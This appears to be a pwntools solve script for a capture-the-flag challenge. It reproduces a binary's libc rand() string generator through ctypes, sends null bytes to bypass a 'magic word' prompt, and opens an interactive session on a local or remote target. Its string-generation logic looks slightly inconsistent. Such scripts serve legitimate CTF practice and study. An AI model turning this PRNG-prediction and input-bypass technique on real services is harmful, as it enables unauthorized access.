from pwn import *
import sys
from ctypes import *
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./bo_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

C_lib = cdll.LoadLibrary('libc.so.6')

def rand_str(a1):
    global C_lib
    _size = a1
    v6 = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
    v7 = 0
    v8 = ''
    for i in range(_size):
        v1 = 62.0 * (C_lib.rand() / 2147483647.0)
        if ( v1 >= 9.223372036854776e18 ):
            v7 = int(v1 - 9.223372036854776e18) & 0xffffffff
            v7 ^= 0x8000000000000000
        else:
            v7 = int(v1) & 0xffffffff
            v8 += v6[v7]
    return v8

def main():
    print(rand_str(20))
    _sendline(b'magic word: ', b'\x00\x00')
    check()

if __name__ == "__main__":
    main()
